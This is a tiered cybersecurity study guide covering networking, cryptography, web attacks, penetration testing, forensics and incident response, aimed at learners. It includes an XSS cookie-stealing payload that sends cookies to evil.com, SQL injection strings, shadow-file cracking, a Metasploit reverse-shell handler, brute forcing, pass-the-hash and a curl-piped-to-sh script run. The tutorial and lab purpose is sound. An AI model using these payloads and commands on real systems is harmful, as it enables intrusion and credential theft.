# Cybersecurity Study Manual

## Complete 4-Level Guide from Beginner to Professional

---

# LEVEL 1: GOOD

## 1.1 Networking Basics

### What is a Network?
A network connects computers so they can communicate. The internet is the largest network.

### The OSI Model (7 Layers)

```
Layer 7: Application  - What the user interacts with (HTTP, FTP, SMTP)
Layer 6: Presentation - Data format, encryption (SSL/TLS, JPEG, ASCII)
Layer 5: Session      - Manages connections (NetBIOS, RPC)
Layer 4: Transport    - Reliable delivery (TCP, UDP)
Layer 3: Network      - Routing and addressing (IP, ICMP, ARP)
Layer 2: Data Link    - Physical addressing (MAC, Ethernet, Switch)
Layer 1: Physical     - Raw bits, cables, radio signals
```

**Mnemonic:** "Please Do Not Throw Sausage Pizza Away" (Physical → Application)

### The TCP/IP Model (4 Layers)

```
4: Application  - HTTP, DNS, SSH, FTP, SMTP
3: Transport    - TCP (reliable), UDP (fast)
2: Internet     - IP addressing, routing
1: Network Link - Ethernet, WiFi, physical
```

### IP Addressing

```bash
# IPv4: 32-bit address (192.168.1.1)
# IPv6: 128-bit address (2001:db8::1)

# Private IP ranges (not routable on internet)
10.0.0.0/8       - Large networks
172.16.0.0/12    - Medium networks
192.168.0.0/16   - Small/home networks

# Special addresses
127.0.0.1        - Localhost (this computer)
0.0.0.0          - All interfaces
255.255.255.255  - Broadcast
```

### TCP vs UDP

| Feature | TCP | UDP |
|---------|-----|-----|
| Connection | Connection-oriented | Connectionless |
| Reliability | Guaranteed delivery | No guarantee |
| Ordering | Preserves order | No ordering |
| Speed | Slower | Faster |
| Use cases | Web, email, file transfer | Streaming, DNS, gaming |

### Common Protocols and Ports

```bash
HTTP    - Port 80   - Web traffic (unencrypted)
HTTPS   - Port 443  - Web traffic (encrypted)
SSH     - Port 22   - Secure remote access
FTP     - Port 21   - File transfer (unencrypted)
DNS     - Port 53   - Domain name resolution
SMTP    - Port 25   - Email sending
DHCP    - Port 67/68 - IP address assignment
```

### Basic Network Commands

```bash
# Check your IP
ip a                    # Linux
ipconfig                # Windows

# Test connectivity
ping 8.8.8.8            # Test if you can reach a host
ping -c 4 google.com    # Send 4 packets

# Trace route
traceroute google.com   # Linux
tracert google.com      # Windows

# DNS lookup
nslookup google.com     # Find IP for domain
dig google.com          # Detailed DNS info

# Check open ports
ss -tuln                # Linux - listening ports
netstat -an             # Windows - all connections
```

---

## 1.2 Operating System Basics

### Linux Fundamentals

```bash
# File system structure
/       - Root directory
/home   - User home directories
/etc    - Configuration files
/var    - Variable data (logs)
/tmp    - Temporary files
/bin    - Essential binaries
/usr    - User system resources
/opt    - Optional software

# Essential commands
whoami          # Who you are
id              # Your user ID and groups
sudo            # Run command as root
apt update      # Update package list (Debian/Ubuntu)
apt install pkg # Install package
systemctl       # Manage services
journalctl      # View system logs
```

### Windows Basics

```bash
# Command prompt
ipconfig        # Network configuration
netstat -an     # Network connections
tasklist        # Running processes
taskkill /PID # Kill process
systeminfo      # System information
whoami          # Current user
net user        # List users

# PowerShell (more powerful)
Get-Process     # List processes
Get-Service     # List services
Get-EventLog    # View event logs
Test-Connection # Ping equivalent
```

### File Permissions (Linux)

```bash
# Permission format: rwx rwx rwx
#                    user group other
# r=4, w=2, x=1

chmod 755 file    # rwxr-xr-x (owner can write)
chmod 644 file    # rw-r--r-- (regular file)
chmod 600 file    # rw------- (private)
chmod +x script   # Make executable
```

---

## 1.3 Security Principles

### The CIA Triad

```
Confidentiality - Only authorized users can access data
    → Encryption, access controls, authentication

Integrity      - Data is accurate and unmodified
    → Hashing, checksums, digital signatures

Availability   - Systems are accessible when needed
    → Redundancy, backups, disaster recovery
```

### Authentication Factors

```
Something you KNOW     - Password, PIN
Something you HAVE     - Phone, token, smart card
Something you ARE      - Fingerprint, face, retina
Somewhere you ARE      - Location, geofencing
Something you DO       - Typing pattern, gait
```

### Defense in Depth

```
Layer 1: Policies & Procedures
Layer 2: Physical Security
Layer 3: Network Security (firewalls, IDS)
Layer 4: System Security (hardening, patching)
Layer 5: Application Security (secure coding)
Layer 6: Data Security (encryption, DLP)
```

### Common Threats

```
Malware       - Viruses, worms, trojans, ransomware
Phishing      - Deceptive emails/websites
MITM          - Intercepting communications
DoS/DDoS      - Overwhelming resources
SQL Injection - Database attacks
XSS           - Client-side script injection
Social Engineering - Manipulating people
Insider Threat - Malicious/negligent employees
```

---

## 1.4 Security Tools Introduction

### Basic Scanning with Nmap

```bash
# Scan a single host
nmap 192.168.1.1

# Scan entire subnet
nmap 192.168.1.0/24

# Common scan types
nmap -sS 192.168.1.1     # SYN scan (stealthy)
nmap -sT 192.168.1.1     # TCP connect scan
nmap -sU 192.168.1.1     # UDP scan

# Service detection
nmap -sV 192.168.1.1     # Version detection
nmap -O 192.168.1.1      # OS detection
nmap -A 192.168.1.1      # Aggressive scan
```

### Packet Capture with tcpdump

```bash
# Capture all traffic on interface
tcpdump -i eth0

# Capture to file
tcpdump -i eth0 -w capture.pcap

# Read capture file
tcpdump -r capture.pcap

# Filter by host
tcpdump host 192.168.1.100

# Filter by port
tcpdump port 80
```

---

## 1.5 Mini-Lab: Network Mapping

```bash
# Lab objectives:
# 1. Find your own IP
# 2. Scan your local network
# 3. Identify devices and their open ports
# 4. Capture and analyze some traffic

# Step 1: Find network info
ip a | grep inet
# Look for something like 192.168.1.x or 10.0.0.x

# Step 2: Scan local network
nmap -sn 192.168.1.0/24   # Ping scan (find live hosts)

# Step 3: Scan a found host
nmap -sV 192.168.1.x       # Version scan

# Step 4: Capture traffic (in another terminal)
tcpdump -i eth0 -c 50 -w test.pcap
# Then visit a website and analyze
```

**Level 1 Complete!** You now understand: networking basics, OS fundamentals, security principles, and basic security tools.

---

# LEVEL 2: SIMPLE

## 2.1 Cryptography

### Symmetric Encryption

```bash
# Same key encrypts and decrypts
# Examples: AES, DES, ChaCha20

# AES encryption with OpenSSL
echo "secret data" > plain.txt
openssl enc -aes-256-cbc -salt -in plain.txt -out encrypted.enc -pass pass:mykey
openssl enc -d -aes-256-cbc -in encrypted.enc -out decrypted.txt -pass pass:mykey

# Check it worked
cat decrypted.txt  # "secret data"
```

### Asymmetric Encryption

```
# Public key encrypts, private key decrypts
# Also used for digital signatures

# RSA key pair generation
openssl genrsa -out private.pem 2048
openssl rsa -in private.pem -pubout -out public.pem

# Encrypt with public key
echo "hello" | openssl rsautl -encrypt -pubin -inkey public.pem > encrypted.bin

# Decrypt with private key
openssl rsautl -decrypt -inkey private.pem -in encrypted.bin
```

### Hashing

```bash
# One-way function - can't reverse
# Used for: passwords, integrity checks, digital signatures

echo -n "password" | md5sum
echo -n "password" | sha256sum
echo -n "password" | sha512sum

# Why hashing matters for security
# Storing passwords: NEVER store plaintext
# Store: hash(password + salt)
# Verify: compare hash(input + stored_salt) with stored_hash
```

### Digital Signatures

```
1. Hash the message
2. Encrypt the hash with sender's private key = signature
3. Receiver decrypts signature with sender's public key
4. Receiver hashes the message
5. If hashes match → authentic + unmodified
```

### TLS/SSL

```
# How HTTPS works:
1. Client connects to server
2. Server sends certificate (contains public key)
3. Client verifies certificate (with CA)
4. Client generates session key, encrypts with server's public key
5. Server decrypts with private key
6. Both use session key for symmetric encryption
```

---

## 2.2 Web Application Security

### OWASP Top 10 Overview

```markdown
1. Broken Access Control        - Users access unauthorized resources
2. Cryptographic Failures       - Weak encryption, exposed data
3. Injection                    - SQL, NoSQL, OS command injection
4. Insecure Design              - Flawed architecture
5. Security Misconfiguration    - Default creds, verbose errors
6. Vulnerable Components        - Outdated libraries
7. Auth Failures                - Weak login mechanisms
8. Data Integrity Failures      - Unsigned updates, deserialization
9. Logging Failures             - No monitoring or alerts
10. SSRF                        - Server-side request forgery
```

### SQL Injection Basics

```sql
-- Vulnerable query
"SELECT * FROM users WHERE username = '" + userInput + "'"

-- Injection
userInput = "' OR '1'='1"
-- Query becomes:
SELECT * FROM users WHERE username = '' OR '1'='1'
-- Returns ALL users!

-- More dangerous
userInput = "'; DROP TABLE users; --"
-- Query becomes:
SELECT * FROM users WHERE username = ''; DROP TABLE users; --'

-- Prevention: Parameterized queries
db.query("SELECT * FROM users WHERE username = ?", [userInput])
```

### Cross-Site Scripting (XSS)

```javascript
// Stored XSS - Malicious script stored on server
// Reflected XSS - Script in URL parameters
// DOM-based XSS - Client-side injection

// Example payloads
<script>alert('XSS')</script>
<img src=x onerror=alert(1)>
<body onload=alert(1)>
<svg onload=alert(1)>

// Cookie stealing payload
<script>fetch('http://evil.com/steal?cookie='+document.cookie)</script>
```

### Burp Suite Basics

```
# Setup
1. Set browser proxy to 127.0.0.1:8080
2. Install Burp's CA certificate
3. Intercept is ON → requests pause in Burp
4. Modify and forward requests

# Key features
Proxy      - Intercept/modify traffic
Repeater   - Resend modified requests
Intruder   - Brute force, fuzzing
Decoder    - Encode/decode data (Base64, URL, hex)
```

---

## 2.3 Malware Analysis

### Types of Malware

```
Virus        - Attaches to files, spreads when executed
Worm         - Self-replicating, spreads via network
Trojan       - Disguised as legitimate software
Ransomware   - Encrypts data, demands payment
Spyware      - Steals information silently
Adware       - Unwanted advertisements
Rootkit      - Hides deep in OS, hard to detect
Keylogger    - Records keystrokes
Botnet       - Controlled by attacker for DDoS, spam
RAT          - Remote Access Trojan (backdoor)
```

### Basic Malware Analysis (Static)

```bash
# 1. Check file type
file suspicious.exe

# 2. Extract strings
strings suspicious.exe | head -50
strings suspicious.exe | grep -i "http\|url\|domain"

# 3. Check with VirusTotal (upload or hash)
sha256sum suspicious.exe
# Go to virustotal.com and search the hash

# 4. Check PE header (Windows executables)
exiftool suspicious.exe
```

### Phishing Detection

```
Check these signs:
1. Urgent language ("Your account will be closed!")
2. Generic greeting ("Dear Customer" not your name)
3. Suspicious sender email (slightly wrong domain)
4. Mismatched URLs (hover before clicking)
5. Grammar and spelling errors
6. Requests for sensitive information
7. Unexpected attachments
8. Too good to be true offers
```

---

## 2.4 Authentication & Access Control

### Password Security

```bash
# Password cracking with John the Ripper
unshadow /etc/passwd /etc/shadow > hashes.txt
john hashes.txt
john --wordlist=/usr/share/wordlists/rockyou.txt.gz hashes.txt

# Password cracking with Hashcat
hashcat -m 0 -a 0 hash.txt rockyou.txt  # MD5
hashcat -m 1000 -a 0 hash.txt rockyou.txt  # NTLM
```

### Multi-Factor Authentication (MFA)

```
Types:
- TOTP: Time-based One-Time Password (Google Authenticator)
- HOTP: HMAC-based One-Time Password
- SMS codes (least secure - SIM swapping risk)
- Hardware tokens (YubiKey, RSA SecurID)
- Push notifications (Duo, Microsoft Authenticator)
- Biometrics (fingerprint, face ID)
```

### Access Control Models

```
DAC  - Discretionary (owner controls access)
MAC  - Mandatory (system controls, labels)
RBAC - Role-Based (access by job function)
ABAC - Attribute-Based (fine-grained, context-aware)
```

---

## 2.5 Mini-Lab: Web Application Reconnaissance

```bash
# 1. Target: Install OWASP WebGoat (local lab)
docker run -p 8080:8080 webgoat/webgoat

# 2. Basic reconnaissance
nmap -sV localhost -p 8080
whatweb http://localhost:8080

# 3. Directory enumeration
gobuster dir -u http://localhost:8080 -w /usr/share/wordlists/dirb/common.txt

# 4. Intercept with Burp Suite
# Set proxy, browse to WebGoat
# Observe requests in Burp Proxy

# 5. Try SQL injection in login form
# Username: admin' OR '1'='1
# Password: anything
```

---

# LEVEL 3: COMPLEX

## 3.1 Penetration Testing Methodology

### The Pentest Process

```
1. Reconnaissance    - Gather information
2. Scanning          - Find live hosts, open ports
3. Enumeration       - Extract detailed info
4. Exploitation      - Gain access
5. Post-Exploitation - Maintain access, pivot
6. Reporting         - Document findings
```

### Information Gathering (OSINT)

```bash
# Passive recon (no direct contact with target)

# DNS enumeration
dig example.com ANY
dig example.com AXFR  # Zone transfer (rarely works)

# WHOIS lookup
whois example.com

# Subdomain discovery
dnsrecon -d example.com
sublist3r -d example.com

# Email harvesting
theHarvester -d example.com -b google

# Google dorking examples
site:example.com filetype:pdf
site:example.com inurl:admin
intitle:"index of" "parent directory"
```

### Scanning & Enumeration

```bash
# Host discovery
nmap -sn 192.168.1.0/24       # Ping scan
nmap -Pn 192.168.1.0/24       # Skip ping (host might block)

# Port scanning
nmap -p- 192.168.1.100        # All 65535 ports
nmap --top-ports 1000 target  # Most common ports

# Service enumeration
nmap -sV -sC target           # Version + default scripts
nmap --script=http-enum target # Web directory enumeration
nmap --script=smb-enum-shares target  # SMB enumeration
```

---

## 3.2 Exploitation

### Metasploit Framework

```bash
msfconsole

# Search for exploits
search ms17_010               # EternalBlue
search apache
search type:exploit platform:linux

# Using an exploit
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 192.168.1.50
set LPORT 4444
exploit -j                     # Run as job

# Post-exploitation
sessions -i 1                  # Interact with session
sysinfo
getuid
hashdump
screenshot
```

### Common Exploitation Techniques

```
Buffer Overflow     - Overwriting memory to execute code
Command Injection  - Injecting OS commands
File Upload        - Uploading malicious files
LFI/RFI            - Local/Remote File Inclusion
SSRF               - Making server request internal resources
Deserialization    - Exploiting unsafe deserialization
```

### Password Attacks

```bash
# Online attacks
hydra -l admin -P passwords.txt ssh://192.168.1.100
hydra -L users.txt -P passwords.txt rdp://192.168.1.100
medusa -h 192.168.1.100 -U users.txt -P passwords.txt -M ssh

# Offline attacks
john --wordlist=rockyou.txt hashes.txt
hashcat -m 0 -a 0 hashes.txt rockyou.txt

# Pass the hash (Windows)
psexec.py WORKGROUP/Administrator@192.168.1.100 -hashes LMHASH:NTHASH
```

### Web Exploitation

```bash
# SQLMap (automated SQL injection)
sqlmap -u "http://target.com/page?id=1" --dbs
sqlmap -u "http://target.com/page?id=1" -D database --tables
sqlmap -u "http://target.com/page?id=1" -D database -T users --dump

# XSS testing
# Test with: <script>alert(1)</script>
# Check if script executes

# Directory traversal
# Test: ../../../../etc/passwd
# Test: ....//....//....//etc/passwd
```

---

## 3.3 Post-Exploitation

### Privilege Escalation (Linux)

```bash
# Check what you can run as sudo
sudo -l

# Check SUID binaries
find / -perm -4000 -type f 2>/dev/null

# Check kernel version (look for exploits)
uname -a

# Check cron jobs
ls -la /etc/cron*
cat /etc/crontab

# Check writable files
find / -writable -type f 2>/dev/null | grep -v proc

# Check for credentials in config files
grep -r "password" /etc/ 2>/dev/null
grep -r "password" /home/ 2>/dev/null

# LinPEAS (automated enumeration)
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh
```

### Privilege Escalation (Windows)

```bash
# Check user privileges
whoami /all
net user

# Check for unquoted service paths
wmic service get name,pathname,displayname | findstr /i "Program Files"

# Check always install elevated
reg query HKCU\Software\Policies\Microsoft\Windows\Installer

# Check for stored credentials
cmdkey /list

# WinPEAS
# Download and run WinPEAS.exe
```

### Lateral Movement

```bash
# Using stolen credentials
ssh administrator@192.168.1.101

# Pass the hash (impacket)
psexec.py domain/user@target -hashes :NThash

# WMI (Windows)
wmic /node:192.168.1.101 /user:admin process call create "cmd.exe /c whoami"

# PsExec (Sysinternals)
psexec \\192.168.1.101 -u admin -p password cmd
```

---

## 3.4 Digital Forensics

### Forensic Process

```
1. Identification  - Recognize incident
2. Preservation    - Secure evidence (image drives)
3. Analysis        - Examine evidence
4. Documentation   - Record findings
5. Presentation    - Report results
```

### Disk Forensics

```bash
# Create forensic image (write-blocker recommended)
dd if=/dev/sda of=image.dd bs=4M conv=noerror,sync
guymager                    # GUI disk imager

# File carving
foremost -i image.dd -o output/
scalpel -i image.dd -o output/

# Autopsy (GUI forensics tool)
autopsy

# Sleuth Kit commands
fls -r image.dd > file_list.txt   # List files
icat image.dd inode_num > file    # Extract file by inode
mactime -b body.txt > timeline.csv # Create timeline
```

### Network Forensics

```bash
# Analyze PCAP with tshark
tshark -r capture.pcap -Y "http.request" -T fields -e http.host -e http.request.uri
tshark -r capture.pcap -Y "dns" -T fields -e dns.qry.name

# Extract files from network capture
foremost -t all -i capture.pcap

# NetworkMiner (Windows GUI)
# Auto-extracts files, credentials, sessions
```

### Memory Forensics (Volatility)

```bash
# Identify profile
volatility -f memory.raw imageinfo

# List processes
volatility -f memory.raw --profile=Win10x64 pslist
volatility -f memory.raw --profile=Win10x64 pstree

# Network connections
volatility -f memory.raw --profile=Win10x64 netscan
volatility -f memory.raw --profile=Win10x64 connections

# Command history
volatility -f memory.raw --profile=Win10x64 cmdscan
volatility -f memory.raw --profile=Win10x64 consoles

# Dump processes
volatility -f memory.raw --profile=Win10x64 procdump -p PID -D dump/

# Extract registry hives
volatility -f memory.raw --profile=Win10x64 hivelist
volatility -f memory.raw --profile=Win10x64 dumpregistry
```

---

## 3.5 Mini-Lab: Basic Pentest Walkthrough

```bash
# Target: Metasploitable 2 (download and run in VM)

# Step 1: Discover target
nmap -sn 192.168.1.0/24
# Find the Metasploitable IP (usually 192.168.1.x)

# Step 2: Scan target
nmap -sV -sC -p- 192.168.1.META

# Step 3: Identify vulnerabilities
# Look for: port 21 (vsftpd), port 80 (web), port 445 (SMB)

# Step 4: Exploit vsftpd (port 21)
msfconsole
search vsftpd
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.1.META
exploit

# Step 5: Post-exploitation
whoami
id
uname -a
```

---

# LEVEL 4: DETAILED

## 4.1 Incident Response

### The IR Process (NIST)

```
1. Preparation      - Have tools, playbooks, contacts ready
2. Detection        - Identify the incident
3. Analysis         - Scope, impact, root cause
4. Containment      - Stop the spread
5. Eradication      - Remove the threat
6. Recovery         - Restore normal operations
7. Post-Incident    - Lessons learned, improve
```

### Detection & Analysis

```bash
# Check for suspicious processes
ps aux | grep -i "miner\|crypto\|malware"
tasklist /M *.dll   # Check loaded DLLs (Windows)

# Check network connections
ss -tup             # All connections with processes
netstat -anob       # Windows - connections with process

# Check for persistence
ls -la /etc/init.d/ /etc/systemd/system/
cat /etc/crontab
# Windows: reg run keys, scheduled tasks

# Check logs
journalctl -u sshd -n 50           # Recent SSH logs
cat /var/log/auth.log | grep "Failed password"  # Failed logins
Get-WinEvent -LogName Security     # Windows security logs
```

### Containment Strategies

```
Short-term:
- Disable compromised accounts
- Block malicious IPs at firewall
- Isolate affected systems (network segmentation)
- Kill malicious processes

Long-term:
- Apply patches
- Reset all credentials
- Implement additional monitoring
- Review and update firewall rules
```

---

## 4.2 Security Operations (SOC)

### SOC Tiers

```
Tier 1: Triage
- Monitor alerts, filter false positives
- Basic investigation
- Escalate to Tier 2

Tier 2: Incident Response
- Deep investigation
- Contain and eradicate
- Forensic analysis

Tier 3: Threat Hunting
- Proactive search for threats
- Advanced malware analysis
- Reverse engineering
```

### SIEM (Security Information and Event Management)

```bash
# Common SIEM queries (Splunk Search Processing Language)

# Failed logins
index=windows EventCode=4625 | stats count by Account_Name, Source_Network_Address

# Multiple failed logins (brute force detection)
index=windows EventCode=4625 | stats count by Account_Name, Source_Network_Address | where count > 10

# All admin activity
index=windows EventCode=4672 | stats count by Account_Name

# Firewall denies
index=firewall action=blocked | stats count by src_ip, dest_ip

# DNS queries to known bad domains
index=dns query IN threat_intel_domains
```

### Alert Triage

```
Severity levels:
Critical - Active breach, data exfiltration
High     - Successful exploitation
Medium   - Suspicious behavior
Low      - Policy violation, anomalies
Info     - Normal activity

Triage checklist:
1. Is this a true positive?
2. What is the scope?
3. Is it ongoing?
4. What data is affected?
5. Does it need immediate containment?
```

---

## 4.3 Compliance & Frameworks

### NIST Cybersecurity Framework

```
IDENTIFY       - Understand risks, assets, capabilities
PROTECT        - Implement safeguards
DETECT         - Identify incidents
RESPOND        - Take action on incidents
RECOVER        - Restore capabilities
```

### Common Compliance Standards

```
PCI DSS (Payment Card Industry)
- Requirements: Firewall, encryption, access control, logging
- Applies to: Any organization handling credit cards

HIPAA (Healthcare)
- Requirements: Data encryption, access logs, breach notification
- Applies to: Healthcare providers, insurers

GDPR (Data Protection)
- Requirements: Consent, data minimization, breach notification (72hrs)
- Applies to: Organizations handling EU citizen data

ISO 27001
- Requirements: ISMS, risk assessment, continuous improvement
- Applies to: Organizations seeking certification
```

### Risk Assessment

```
Risk = Likelihood × Impact

Qualitative:
High/Medium/Low for both likelihood and impact

Quantitative:
ALE = SLE × ARO
- SLE (Single Loss Expectancy) = Asset Value × Exposure Factor
- ARO (Annualized Rate of Occurrence)
- ALE (Annualized Loss Expectancy)
```

---

## 4.4 Cloud Security

### Shared Responsibility Model

```
On-Premises: You manage everything
IaaS (AWS EC2): You manage OS and above
PaaS (Heroku): You manage app and data
SaaS (Gmail): Provider manages everything
```

### Cloud Security Best Practices

```
IAM:
- Least privilege principle
- Use roles, not individual users
- Enable MFA for all users
- Rotate keys regularly

Data:
- Encrypt at rest (AES-256)
- Encrypt in transit (TLS)
- Use KMS for key management
- Enable bucket policies (don't make S3 public)

Network:
- Use VPCs and security groups
- Implement network segmentation
- Use WAF for web applications
- Enable VPC flow logs

Monitoring:
- Enable CloudTrail/AWS Config
- Set up alerts for unusual activity
- Use GuardDuty for threat detection
- Regular security assessments
```

### Cloud Security Tools

```bash
# AWS
# AWS Config - Resource compliance
# GuardDuty - Threat detection
# Security Hub - Central security dashboard
# Inspector - Vulnerability assessment

# GCP
# Security Command Center
# Cloud Armor - WAF
# VPC Service Controls

# Azure
# Defender for Cloud
# Sentinel - SIEM
# Policy - Compliance
```

---

## 4.5 Capstone Project: Full Security Assessment

```bash
# Complete Security Assessment Plan

# Phase 1: Reconnaissance
echo "Phase 1: Reconnaissance"
whois example.com
dig example.com ANY
nslookup example.com

# Phase 2: Scanning
echo "Phase 2: Scanning"
nmap -sV -sC -p- target_ip
nmap --script=vuln target_ip

# Phase 3: Web Enumeration
echo "Phase 3: Web Enumeration"
gobuster dir -u http://target -w /usr/share/wordlists/dirb/common.txt
nikto -h http://target

# Phase 4: Vulnerability Assessment
echo "Phase 4: Vulnerability Assessment"
# Check for common vulnerabilities
# SQL injection, XSS, default credentials
# Outdated software versions

# Phase 5: Exploitation (authorized only)
echo "Phase 5: Exploitation"
# Attempt controlled exploitation
# Document proof of concept

# Phase 6: Post-Exploitation
echo "Phase 6: Post-Exploitation"
# Document what access was gained
# Identify sensitive data exposure
# Map lateral movement paths

# Phase 7: Reporting
echo "Phase 7: Reporting"
# Executive summary
# Technical findings
# Risk ratings
# Remediation recommendations
# Evidence screenshots
```

---

## Final Words

You've completed all 4 levels of the Cybersecurity Study Manual. Here's what you've learned:

| Level | Topics | Can Do |
|-------|--------|--------|
| GOOD | Networking, OS, security principles, basic tools | Understand how systems work |
| SIMPLE | Cryptography, web security, malware, access control | Identify and protect against threats |
| COMPLEX | Pentesting, exploitation, forensics, post-exploitation | Conduct security assessments |
| DETAILED | IR, SOC, compliance, cloud security, capstone | Operate as a security professional |

**Next steps:** Certifications (Security+, CEH, OSCP), specialize (pentesting, SOC, forensics, GRC), practice on TryHackMe/HackTheBox, build a home lab.

---

*Stay curious. Stay ethical. Keep learning.*
